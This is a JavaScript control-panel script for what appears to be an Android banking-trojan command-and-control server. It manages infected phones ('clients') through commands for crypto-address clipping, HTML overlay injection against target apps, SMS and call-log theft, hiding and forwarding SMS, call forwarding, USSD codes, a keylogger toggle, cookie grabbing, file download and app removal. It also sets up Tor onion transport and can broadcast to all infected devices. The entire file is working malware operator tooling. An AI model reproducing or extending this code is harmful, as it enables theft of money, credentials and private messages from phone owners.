(function () {
    "use strict";

    var selectedUid = null;
    var activeTab = "overview";
    var cachedClients = [];
    var selectedDatasets = {};
    var lastDataUid = null;
    var lastDataTs = 0;

    var CMD_FIELDS = {
        setclipper: [
            { key: "eth", label: "ETH Address", placeholder: "0x...", def: "" },
            { key: "btc", label: "BTC Address", placeholder: "bc1...", def: "" },
            { key: "enabled", label: "Enabled (1 or 0)", placeholder: "1", def: "1" }
        ],
        settransport: [
            { key: "mode", label: "Mode (normal or tor)", placeholder: "tor", def: "tor" },
            { key: "proxy_host", label: "SOCKS5 Host", placeholder: "127.0.0.1", def: "127.0.0.1" },
            { key: "proxy_port", label: "SOCKS5 Port", placeholder: "9050", def: "9050" },
            { key: "url", label: "Endpoint URL / .onion (optional)", placeholder: "http://...onion:80", def: "" }
        ],
        setheartbeat: [
            { key: "sec", label: "Heartbeat Interval (5-300s)", placeholder: "15", def: "15" }
        ],
        startinject: [{ key: "app", label: "Target Package", placeholder: "com.example.app", def: "" }],
        addwaitview: [
            { key: "text", label: "Overlay Message", placeholder: "System update in progress...", def: "Please wait..." },
            { key: "colorback", label: "Background Hex", placeholder: "#000000", def: "#000000" },
            { key: "colortext", label: "Text Hex", placeholder: "#ffffff", def: "#ffffff" }
        ],
        push: [
            { key: "app", label: "Target Package", placeholder: "com.android.chrome", def: "com.android.chrome" },
            { key: "title", label: "Notification Title", placeholder: "Update", def: "System Notice" },
            { key: "text", label: "Notification Text", placeholder: "Action required", def: "Tap to continue" }
        ],
        getsms: [{ key: "arg1", label: "Message Limit", placeholder: "100", def: "100" }],
        getcallhistory: [{ key: "cnt", label: "Max Entries", placeholder: "50", def: "50" }],
        fmmanager: [
            { key: "extra", label: "Mode (ls or dl)", placeholder: "ls", def: "ls" },
            { key: "path", label: "Remote Path", placeholder: "/sdcard", def: "/sdcard" }
        ],
        openurl: [{ key: "url", label: "URL", placeholder: "https://example.com", def: "" }],
        openapp: [{ key: "arg1", label: "Package Name", placeholder: "com.android.chrome", def: "" }],
        sendsms: [
            { key: "number", label: "Phone Number", placeholder: "+15551234567", def: "" },
            { key: "text", label: "Message Text", placeholder: "Hello", def: "" },
            { key: "sim", label: "SIM (sim1 or sim2)", placeholder: "sim1", def: "sim1" }
        ],
        sendsmsall: [
            { key: "text", label: "Message Text", placeholder: "Hello", def: "" },
            { key: "sim", label: "SIM (sim1 or sim2)", placeholder: "sim1", def: "sim1" }
        ],
        startussd: [
            { key: "ussd", label: "USSD Code", placeholder: "*#06#", def: "*#06#" },
            { key: "sim", label: "SIM (sim1 or sim2)", placeholder: "sim1", def: "sim1" }
        ],
        forwardcall: [
            { key: "number", label: "Forward To Number", placeholder: "+15551234567", def: "" },
            { key: "sim", label: "SIM (sim1 or sim2)", placeholder: "sim1", def: "sim1" }
        ],
        forwardsms: [{ key: "number", label: "Forward Number", placeholder: "+15551234567", def: "" }],
        makecall: [{ key: "arg1", label: "Phone Number", placeholder: "+15551234567", def: "" }],
        addcontact: [
            { key: "arg1", label: "Phone Number", placeholder: "+15551234567", def: "" },
            { key: "arg2", label: "Contact Name", placeholder: "Support", def: "" }
        ],
        downloadimage: [{ key: "arg1", label: "Remote Image Path", placeholder: "/sdcard/DCIM/Camera/img.jpg", def: "" }],
        cookie: [{ key: "url", label: "Target URL", placeholder: "https://example.com", def: "" }],
        clearcache: [{ key: "app", label: "Package Name", placeholder: "com.android.chrome", def: "" }],
        deleteapplication: [{ key: "app", label: "Package Name", placeholder: "com.example.app", def: "" }],
        onkeyevent: [{ key: "key", label: "Key (back/home/recents/lock/power_dialog)", placeholder: "home", def: "home" }],
        cuttext: [{ key: "text", label: "Text", placeholder: "Text", def: "" }]
    };

    function showMsg(kind, msg) {
        var banner = document.getElementById("feedbackBanner");
        var text = document.getElementById("feedbackText");
        if (banner && text) {
            banner.className = "feedback-banner is-visible is-" + kind;
            text.textContent = msg;
        }
    }

    function fmtAgo(ts) {
        if (!ts) {
            return "never";
        }
        var diff = Math.max(0, Math.floor(Date.now() / 1000) - ts);
        if (diff < 60) {
            return diff + "s ago";
        }
        if (diff < 3600) {
            return Math.floor(diff / 60) + "m ago";
        }
        return Math.floor(diff / 3600) + "h ago";
    }

    function permTag(label, val) {
        var active = val === true || val === "true";
        return '<span class="status-pill ' + (active ? 'is-ok' : '') + '">' + label + ': ' + (active ? 'ON' : 'OFF') + '</span>';
    }

    function escapeHtml(s) {
        return String(s == null ? "" : s)
            .replace(/&/g, "&amp;")
            .replace(/</g, "&lt;")
            .replace(/>/g, "&gt;")
            .replace(/"/g, "&quot;");
    }

    function renderDynamicCmdFields() {
        var cmdEl = document.getElementById("cmdSelect");
        var host = document.getElementById("cmdDynamicFields");
        if (!cmdEl || !host) {
            return;
        }
        var cmd = cmdEl.value;
        var fields = CMD_FIELDS[cmd];
        if (!fields) {
            host.innerHTML = '<div class="input-el">' +
                '<label class="input-label">Parameters / Raw Payload JSON</label>' +
                '<input id="cmdPayload" class="input-style" type="text" value="{}">' +
                '</div>';
            return;
        }
        var html = '<div class="row gy-2 gx-2">';
        for (var i = 0; i < fields.length; i++) {
            var f = fields[i];
            var colClass = fields.length > 1 ? "col-lg-4" : "col-lg-12";
            html += '<div class="' + colClass + '">' +
                '<div class="input-el" style="margin-bottom:4px;">' +
                    '<label class="input-label">' + escapeHtml(f.label) + '</label>' +
                    '<input class="input-style cmd-dyn-input" data-key="' + escapeHtml(f.key) + '" type="text" placeholder="' + escapeHtml(f.placeholder) + '" value="' + escapeHtml(f.def || "") + '">' +
                '</div>' +
            '</div>';
        }
        html += '</div>';
        host.innerHTML = html;
    }

    function collectCmdPayload() {
        var dyn = document.querySelectorAll(".cmd-dyn-input");
        if (dyn.length) {
            var obj = {};
            for (var i = 0; i < dyn.length; i++) {
                obj[dyn[i].getAttribute("data-key")] = dyn[i].value.trim();
            }
            return obj;
        }
        var raw = document.getElementById("cmdPayload");
        return JSON.parse((raw && raw.value.trim()) || "{}");
    }

    function fetchClientDatasets(uid, force) {
        if (!uid) {
            return;
        }
        var now = Date.now();
        if (!force && lastDataUid === uid && (now - lastDataTs) < 4000) {
            return;
        }
        lastDataUid = uid;
        lastDataTs = now;
        fetch("/api/clients/" + encodeURIComponent(uid) + "/data", { headers: { "Accept": "application/json" } })
            .then(function (r) { return r.ok ? r.json() : null; })
            .then(function (res) {
                if (!res || !res.datasets) {
                    return;
                }
                selectedDatasets[uid] = res.datasets;
                if (selectedUid === uid) {
                    renderInspector(false);
                }
            })
            .catch(function () {});
    }

    function dispatchCommand(uid, cmdName, payloadObj) {
        if (!uid) {
            showMsg("error", "Select a client first.");
            return;
        }
        fetch("/api/clients/" + encodeURIComponent(uid) + "/command", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ command: cmdName, payload: payloadObj })
        })
            .then(function (r) { return r.json().then(function (d) { return { ok: r.ok, d: d }; }); })
            .then(function (res) {
                if (!res.ok) {
                    showMsg("error", res.d.detail || res.d.error || "Command dispatch failed");
                } else {
                    showMsg("success", "Dispatched '" + cmdName + "' to " + uid + " (" + res.d.delivery + ", id=" + res.d.id + ").");
                    setTimeout(function () {
                        loadClients();
                        fetchClientDatasets(uid, true);
                    }, 1200);
                }
            })
            .catch(function (err) {
                showMsg("error", "Dispatch error: " + err.message);
            });
    }

    function renderTabBody(client, ds) {
        var body = document.getElementById("inspTabBody");
        if (!body) {
            return;
        }
        if (activeTab === "overview") {
            var overview = Object.assign({}, client);
            delete overview.logs;
            delete overview.command_history;
            body.innerHTML = '<pre class="console-box">' + escapeHtml(JSON.stringify(overview, null, 2)) + '</pre>';
        } else if (activeTab === "apps") {
            var apps = ds.apps || [];
            if (!apps.length) {
                body.innerHTML = '<p class="empty-state">No installed apps collected yet. Click "Get Apps" or "Refresh Apps".</p>';
                return;
            }
            var h = '<div class="artifact-list">';
            for (var i = 0; i < apps.length; i++) {
                var pkg = typeof apps[i] === "string" ? apps[i] : JSON.stringify(apps[i]);
                h += '<div class="artifact-item" style="padding:7px 12px;">' +
                    '<span class="artifact-name">' + escapeHtml(pkg) + '</span>' +
                    '<div class="artifact-actions">' +
                        '<button type="button" class="btn-sm launch-pkg-btn" data-pkg="' + escapeHtml(pkg) + '">Launch</button>' +
                        '<button type="button" class="btn-sm inj-pkg-btn" data-pkg="' + escapeHtml(pkg) + '">Inject</button>' +
                    '</div>' +
                '</div>';
            }
            h += '</div>';
            body.innerHTML = h;
            var lbtns = body.querySelectorAll(".launch-pkg-btn");
            for (var b = 0; b < lbtns.length; b++) {
                lbtns[b].addEventListener("click", function (evt) {
                    dispatchCommand(client.uid, "openapp", { arg1: evt.currentTarget.getAttribute("data-pkg") });
                });
            }
            var ibtns = body.querySelectorAll(".inj-pkg-btn");
            for (var x = 0; x < ibtns.length; x++) {
                ibtns[x].addEventListener("click", function (evt) {
                    dispatchCommand(client.uid, "startinject", { app: evt.currentTarget.getAttribute("data-pkg") });
                });
            }
        } else if (activeTab === "contacts") {
            var contacts = ds.contacts || [];
            body.innerHTML = contacts.length
                ? '<pre class="console-box">' + escapeHtml(JSON.stringify(contacts, null, 2)) + '</pre>'
                : '<p class="empty-state">No contacts collected yet. Click "Get Contacts".</p>';
        } else if (activeTab === "sms") {
            var sms = ds.sms || [];
            body.innerHTML = sms.length
                ? '<pre class="console-box">' + escapeHtml(JSON.stringify(sms, null, 2)) + '</pre>'
                : '<p class="empty-state">No SMS messages collected yet. Click "Get SMS".</p>';
        } else if (activeTab === "calls") {
            var calls = ds.call_logs || [];
            body.innerHTML = calls.length
                ? '<pre class="console-box">' + escapeHtml(JSON.stringify(calls, null, 2)) + '</pre>'
                : '<p class="empty-state">No call logs collected yet. Click "Call Logs".</p>';
        } else if (activeTab === "files") {
            var files = ds.files || [];
            var media = client.media || [];
            var out = "";
            if (media.length) {
                out += '<div class="artifact-list" style="margin-bottom:12px;">';
                for (var m = 0; m < media.length; m++) {
                    var art = media[m];
                    out += '<div class="artifact-item">' +
                        '<span class="artifact-name">' + escapeHtml(art.name) + ' (' + escapeHtml(art.kind) + ', ' + escapeHtml(art.size) + ' bytes)</span>' +
                        '<a class="btn-sm" target="_blank" href="/api/clients/' + encodeURIComponent(client.uid) + '/artifact/' + encodeURIComponent(art.name) + '">Open / Download</a>' +
                    '</div>';
                }
                out += '</div>';
            }
            if (files.length) {
                out += '<pre class="console-box">' + escapeHtml(JSON.stringify(files, null, 2)) + '</pre>';
            } else if (!media.length) {
                out = '<p class="empty-state">No files or captured media yet. Click "List /sdcard" or "Screenshot".</p>';
            }
            body.innerHTML = out;
        } else {
            var lines = [];
            var hist = client.command_history || [];
            for (var y = 0; y < hist.length; y++) {
                lines.push("[CMD " + hist[y].status + " " + fmtAgo(hist[y].ts) + "] " + hist[y].command + " " + JSON.stringify(hist[y].payload || {}));
            }
            var logs = client.logs || [];
            for (var z = 0; z < logs.length; z++) {
                lines.push("[" + (logs[z].type || "log") + " " + fmtAgo(logs[z].ts) + "] " + (logs[z].logs || ""));
            }
            body.innerHTML = '<pre class="console-box">' + escapeHtml(lines.length ? lines.join("\n") : "No logs or command history yet.") + '</pre>';
        }
    }

    function renderInspector(scrollIntoView) {
        var panel = document.getElementById("clientInspector");
        var uidLabel = document.getElementById("inspUidLabel");
        var exportBtn = document.getElementById("exportClientBtn");
        if (!panel) {
            return;
        }
        var client = null;
        for (var i = 0; i < cachedClients.length; i++) {
            if (cachedClients[i].uid === selectedUid) {
                client = cachedClients[i];
                break;
            }
        }
        if (!client) {
            panel.style.display = "none";
            return;
        }
        panel.style.display = "block";
        uidLabel.textContent = client.uid;
        if (exportBtn) {
            exportBtn.href = "/api/clients/" + encodeURIComponent(client.uid) + "/export";
        }
        var ds = selectedDatasets[client.uid] || {};
        var counts = client.counts || {};
        document.getElementById("cntApps").textContent = (ds.apps ? ds.apps.length : (counts.apps || 0));
        document.getElementById("cntContacts").textContent = (ds.contacts ? ds.contacts.length : (counts.contacts || 0));
        document.getElementById("cntSms").textContent = (ds.sms ? ds.sms.length : (counts.sms || 0));
        document.getElementById("cntCalls").textContent = (ds.call_logs ? ds.call_logs.length : (counts.call_logs || 0));
        document.getElementById("cntFiles").textContent = (ds.files ? ds.files.length : (counts.files || 0)) + (client.media || []).length;

        renderTabBody(client, ds);
        fetchClientDatasets(client.uid, false);
        if (scrollIntoView) {
            panel.scrollIntoView({ behavior: "smooth", block: "start" });
        }
    }

    function renderClients(clients) {
        cachedClients = clients || [];
        var container = document.getElementById("clientsList");
        if (!container) {
            return;
        }
        if (!cachedClients.length) {
            container.innerHTML = '<p class="empty-state">No clients connected yet. Build an APK pointing URL-IRC-Chat to your endpoint host:8443.</p>';
            renderInspector(false);
            return;
        }
        if (!selectedUid) {
            selectedUid = cachedClients[0].uid;
        }

        var html = "";
        for (var i = 0; i < cachedClients.length; i++) {
            var c = cachedClients[i];
            var isSel = c.uid === selectedUid;
            var counts = c.counts || {};
            var badge = c.online ? '<span class="status-pill is-ok">ONLINE</span>' : '<span class="status-pill is-warn">OFFLINE</span>';
            var title = escapeHtml((c.manufacturer || "") + " " + (c.device || c.uid));
            var meta = "UID: " + escapeHtml(c.uid) +
                " | Tag: " + escapeHtml(c.tag || "-") +
                " | Android " + escapeHtml(c.version || "?") + " (SDK " + escapeHtml(c.sdk || "?") + ")" +
                " | Bat: " + escapeHtml(c.batteryLevel || "?") + "%" +
                " | IP: " + escapeHtml(c.wifiIpAddress || c.peer_ip || "?") +
                " | Seen: " + fmtAgo(c.last_seen);

            html += '<div class="artifact-item ' + (isSel ? 'is-selected' : '') + '" style="flex-direction:column;align-items:stretch;">' +
                '<div style="display:flex;justify-content:space-between;align-items:center;gap:12px;flex-wrap:wrap;">' +
                    '<div>' +
                        '<div class="artifact-name">' + badge + ' ' + title + '</div>' +
                        '<div style="font-size:0.78rem;opacity:0.8;margin-top:4px;">' + meta + '</div>' +
                    '</div>' +
                    '<div class="artifact-actions">' +
                        '<button type="button" class="btn-sm manage-client-btn" data-uid="' + escapeHtml(c.uid) + '">' + (isSel ? 'Managing' : 'Manage') + '</button>' +
                        '<button type="button" class="btn-sm btn-danger delete-client-btn" data-uid="' + escapeHtml(c.uid) + '">Remove</button>' +
                    '</div>' +
                '</div>' +
                '<div class="status-pills" style="margin-top:6px;">' +
                    permTag("ACC", c.accessibility) +
                    permTag("ADM", c.admin) +
                    permTag("OVL", c.overlay_permission) +
                    permTag("SMS", c.sms_permission) +
                    permTag("CNT", c.contacts_permission) +
                    '<span class="status-pill">Transport: ' + escapeHtml((c.transportMode || "normal").toUpperCase()) + '</span>' +
                    '<span class="status-pill">Apps: ' + (counts.apps || 0) + '</span>' +
                    '<span class="status-pill">Clipper: ' + (c.clipper_hits || 0) + '</span>' +
                '</div>' +
            '</div>';
        }
        container.innerHTML = html;

        var manageBtns = container.querySelectorAll(".manage-client-btn");
        for (var m = 0; m < manageBtns.length; m++) {
            manageBtns[m].addEventListener("click", function (evt) {
                selectedUid = evt.currentTarget.getAttribute("data-uid");
                fetchClientDatasets(selectedUid, true);
                renderClients(cachedClients);
                renderInspector(true);
            });
        }
        var delBtns = container.querySelectorAll(".delete-client-btn");
        for (var d = 0; d < delBtns.length; d++) {
            delBtns[d].addEventListener("click", function (evt) {
                var uid = evt.currentTarget.getAttribute("data-uid");
                fetch("/api/clients/" + encodeURIComponent(uid) + "/delete", { method: "POST" })
                    .then(function () {
                        if (selectedUid === uid) {
                            selectedUid = null;
                        }
                        loadClients();
                    });
            });
        }
        renderInspector(false);
    }

    function renderInjections(injections) {
        var box = document.getElementById("injectionsList");
        if (!box) {
            return;
        }
        if (!injections || !injections.length) {
            box.innerHTML = '<p class="empty-state">No HTML injection templates registered.</p>';
            return;
        }
        var h = "";
        for (var i = 0; i < injections.length; i++) {
            var inj = injections[i];
            h += '<div class="artifact-item">' +
                '<span class="artifact-name">' + escapeHtml(inj.inject) + ' (b64 len=' + inj.html_len + ')</span>' +
                '<button type="button" class="btn-sm btn-danger del-inj-btn" data-pkg="' + escapeHtml(inj.inject) + '">Remove</button>' +
            '</div>';
        }
        box.innerHTML = h;
        var btns = box.querySelectorAll(".del-inj-btn");
        for (var j = 0; j < btns.length; j++) {
            btns[j].addEventListener("click", function (evt) {
                var pkg = evt.currentTarget.getAttribute("data-pkg");
                fetch("/api/injections/" + encodeURIComponent(pkg) + "/delete", { method: "POST" })
                    .then(function () { loadClients(); });
            });
        }
    }

    function loadClients() {
        fetch("/api/clients", { headers: { "Accept": "application/json" } })
            .then(function (r) { return r.ok ? r.json() : null; })
            .then(function (data) {
                if (!data) {
                    return;
                }
                var epState = document.getElementById("epStateBadge");
                var epCounts = document.getElementById("epCountsBadge");
                var epUptime = document.getElementById("epUptimeBadge");
                var epMem = document.getElementById("epMemBadge");
                var list = data.clients || [];
                var online = 0;
                for (var i = 0; i < list.length; i++) {
                    if (list[i].online) {
                        online++;
                    }
                }
                if (epState) {
                    epState.className = "status-pill " + (data.endpoint_online ? "is-ok" : "is-warn");
                    epState.textContent = data.endpoint_online ? "Status: ACTIVE :8443" : "Status: STOPPED";
                }
                if (epCounts) {
                    epCounts.textContent = "Nodes: " + online + " online / " + list.length + " total";
                }
                if (epUptime && data.server) {
                    epUptime.textContent = "Uptime: " + (data.server.uptime_sec || 0) + "s | Sockets: " + (data.server.active_sockets || 0);
                }
                if (epMem && data.server) {
                    epMem.textContent = "Sessions: " + (data.server.session_cache_size || 0);
                }
                if (data.config) {
                    var fieldsMap = [
                        ["cfgAesKey", data.config.aes_key],
                        ["cfgAesIv", data.config.aes_iv],
                        ["cfgClipEth", data.config.clipperEth],
                        ["cfgClipBtc", data.config.clipperBtc],
                        ["cfgTransportMode", data.config.transportMode || "normal"],
                        ["cfgProxyHost", data.config.proxyHost || "127.0.0.1"],
                        ["cfgProxyPort", data.config.proxyPort || "9050"],
                        ["cfgHeartbeatSec", data.config.heartbeatSec || "15"]
                    ];
                    for (var f = 0; f < fieldsMap.length; f++) {
                        var el = document.getElementById(fieldsMap[f][0]);
                        if (el && !el.dataset.init && fieldsMap[f][1] != null) {
                            el.value = fieldsMap[f][1];
                            el.dataset.init = "1";
                        }
                    }
                    var checksMap = [
                        ["polPush", !!data.config.policy_push],
                        ["polKeylogger", data.config.keylogger === "1"],
                        ["polHideSms", data.config.hideSMS === "1"],
                        ["polReadPush", data.config.readPush === "1"],
                        ["polClipEnabled", data.config.clipperEnabled !== "0"]
                    ];
                    for (var c = 0; c < checksMap.length; c++) {
                        var cel = document.getElementById(checksMap[c][0]);
                        if (cel && !cel.dataset.init) {
                            cel.checked = checksMap[c][1];
                            cel.dataset.init = "1";
                        }
                    }
                }
                renderClients(list);
                renderInjections(data.injections || []);
            })
            .catch(function () {});

        var logFilter = document.getElementById("logFilterInput");
        if (document.getElementById("serverLogsBox")) {
            fetch("/api/endpoint/logs", { headers: { "Accept": "application/json" } })
                .then(function (r) { return r.ok ? r.json() : null; })
                .then(function (data) {
                    var box = document.getElementById("serverLogsBox");
                    if (box && data && data.lines) {
                        var needle = logFilter ? logFilter.value.trim().toLowerCase() : "";
                        var lines = needle
                            ? data.lines.filter(function (ln) { return ln.toLowerCase().indexOf(needle) !== -1; })
                            : data.lines;
                        box.textContent = lines.length ? lines.join("\n") : "No matching endpoint logs recorded.";
                    }
                })
                .catch(function () {});
        }
    }

    function sendServerControl(action, extra) {
        var payload = Object.assign({ action: action }, extra || {});
        return fetch("/api/endpoint/control", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify(payload)
        })
            .then(function (r) { return r.json().then(function (d) { return { ok: r.ok, d: d }; }); })
            .then(function (res) {
                if (!res.ok) {
                    showMsg("error", res.d.detail || res.d.error || ("Action '" + action + "' failed"));
                } else {
                    showMsg("success", "Endpoint action '" + action + "' completed.");
                    loadClients();
                }
            });
    }

    function bindClick(id, handler) {
        var el = document.getElementById(id);
        if (el) {
            el.addEventListener("click", handler);
        }
    }

    var cmdSelectEl = document.getElementById("cmdSelect");
    if (cmdSelectEl) {
        cmdSelectEl.addEventListener("change", renderDynamicCmdFields);
        renderDynamicCmdFields();
    }

    var tabBtns = document.querySelectorAll("#inspTabs .tab-btn");
    for (var t = 0; t < tabBtns.length; t++) {
        tabBtns[t].addEventListener("click", function (evt) {
            for (var k = 0; k < tabBtns.length; k++) {
                tabBtns[k].classList.remove("is-active");
            }
            evt.currentTarget.classList.add("is-active");
            activeTab = evt.currentTarget.getAttribute("data-tab");
            renderInspector(false);
        });
    }

    var quickBtns = document.querySelectorAll(".quick-cmd-btn");
    for (var q = 0; q < quickBtns.length; q++) {
        quickBtns[q].addEventListener("click", function (evt) {
            var cmd = evt.currentTarget.getAttribute("data-cmd");
            var payload = JSON.parse(evt.currentTarget.getAttribute("data-payload") || "{}");
            dispatchCommand(selectedUid, cmd, payload);
        });
    }

    bindClick("sendCmdBtn", function () {
        if (!cmdSelectEl) {
            return;
        }
        var cmd = cmdSelectEl.value;
        var payloadObj;
        try {
            payloadObj = collectCmdPayload();
        } catch (e) {
            showMsg("error", "Invalid JSON in Payload field.");
            return;
        }
        dispatchCommand(selectedUid, cmd, payloadObj);
    });

    bindClick("refreshClientsBtn", function () {
        loadClients();
        if (selectedUid) {
            fetchClientDatasets(selectedUid, true);
        }
    });
    bindClick("epStartBtn", function () { sendServerControl("start"); });
    bindClick("epRestartBtn", function () { sendServerControl("restart"); });
    bindClick("epStopBtn", function () { sendServerControl("stop"); });
    bindClick("epClearOfflineBtn", function () { sendServerControl("clear_offline"); });
    bindClick("clearLogsBtn", function () { sendServerControl("clear_logs"); });
    bindClick("broadcastBtn", function () {
        var sel = document.getElementById("broadcastCmdSelect");
        if (!sel) {
            return;
        }
        sendServerControl("broadcast", { command: sel.value, payload: {}, online_only: true });
    });

    var logFilterEl = document.getElementById("logFilterInput");
    if (logFilterEl) {
        logFilterEl.addEventListener("input", loadClients);
    }

    bindClick("previewInjBtn", function () {
        var wrap = document.getElementById("injPreviewWrap");
        var frame = document.getElementById("injPreviewFrame");
        var htmlInput = document.getElementById("injHtml");
        if (wrap && frame && htmlInput) {
            wrap.style.display = "";
            frame.srcdoc = htmlInput.value || "<p style='font-family:sans-serif;padding:16px;'>Empty template</p>";
        }
    });

    var saveInjBtn = document.getElementById("saveInjBtn");
    if (saveInjBtn) {
        saveInjBtn.addEventListener("click", function () {
            var pkg = document.getElementById("injPkg").value.trim();
            var html = document.getElementById("injHtml").value;
            fetch("/api/injections", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify({ inject: pkg, html: html, active: true })
            })
                .then(function (r) { return r.json().then(function (d) { return { ok: r.ok, d: d }; }); })
                .then(function (res) {
                    if (!res.ok) {
                        showMsg("error", res.d.detail || res.d.error || "Injection registration failed");
                    } else {
                        showMsg("success", "Registered injection template for " + pkg);
                        loadClients();
                    }
                });
        });
    }

    var saveCfgBtn = document.getElementById("saveCfgBtn");
    if (saveCfgBtn) {
        saveCfgBtn.addEventListener("click", function () {
            var payload = {
                aes_key: document.getElementById("cfgAesKey").value.trim(),
                aes_iv: document.getElementById("cfgAesIv").value.trim(),
                clipperEth: document.getElementById("cfgClipEth").value.trim(),
                clipperBtc: document.getElementById("cfgClipBtc").value.trim(),
                clipperEnabled: document.getElementById("polClipEnabled").checked ? "1" : "0",
                policy_push: !!document.getElementById("polPush").checked,
                keylogger: document.getElementById("polKeylogger").checked ? "1" : "0",
                hideSMS: document.getElementById("polHideSms").checked ? "1" : "0",
                readPush: document.getElementById("polReadPush").checked ? "1" : "0",
                transportMode: (document.getElementById("cfgTransportMode") || { value: "normal" }).value,
                proxyHost: (document.getElementById("cfgProxyHost") || { value: "127.0.0.1" }).value.trim(),
                proxyPort: (document.getElementById("cfgProxyPort") || { value: "9050" }).value.trim(),
                heartbeatSec: (document.getElementById("cfgHeartbeatSec") || { value: "15" }).value.trim()
            };
            fetch("/api/endpoint/config", {
                method: "POST",
                headers: { "Content-Type": "application/json" },
                body: JSON.stringify(payload)
            })
                .then(function (r) { return r.json().then(function (d) { return { ok: r.ok, d: d }; }); })
                .then(function (res) {
                    if (!res.ok) {
                        showMsg("error", res.d.detail || res.d.error || "Config update failed");
                    } else {
                        showMsg("success", "Endpoint Server & Clipper configuration saved.");
                    }
                });
        });
    }

    function refreshTorStatus() {
        var stBadge = document.getElementById("torStatusBadge");
        var onBadge = document.getElementById("torOnionBadge");
        if (!stBadge && !onBadge) {
            return;
        }
        fetch("/api/endpoint/tor", { headers: { "Accept": "application/json" } })
            .then(function (r) { return r.ok ? r.json() : null; })
            .then(function (d) {
                if (!d) {
                    return;
                }
                if (stBadge) {
                    stBadge.className = "status-pill " + (d.running ? "is-ok" : "is-warn");
                    stBadge.textContent = d.running ? ("Tor: ACTIVE (SOCKS5 :" + d.socks_port + ")") : "Tor: STOPPED";
                }
                if (onBadge) {
                    onBadge.textContent = d.onion_url ? ("Onion: " + d.onion_url) : "Onion: Not provisioned";
                }
            })
            .catch(function () {});
    }

    function sendTorAction(action) {
        fetch("/api/endpoint/tor", {
            method: "POST",
            headers: { "Content-Type": "application/json" },
            body: JSON.stringify({ action: action })
        })
            .then(function (r) { return r.json().then(function (d) { return { ok: r.ok, d: d }; }); })
            .then(function (res) {
                if (!res.ok) {
                    showMsg("error", res.d.detail || res.d.error || ("Tor action '" + action + "' failed"));
                } else {
                    showMsg("success", res.d.onion_url ? ("Tor active: " + res.d.onion_url) : ("Tor '" + action + "' complete."));
                    refreshTorStatus();
                }
            });
    }

    bindClick("torStartBtn", function () { sendTorAction("start"); });
    bindClick("torRotateBtn", function () { sendTorAction("new_identity"); });
    bindClick("torStopBtn", function () { sendTorAction("stop"); });

    loadClients();
    refreshTorStatus();
    setInterval(loadClients, 5000);
})();
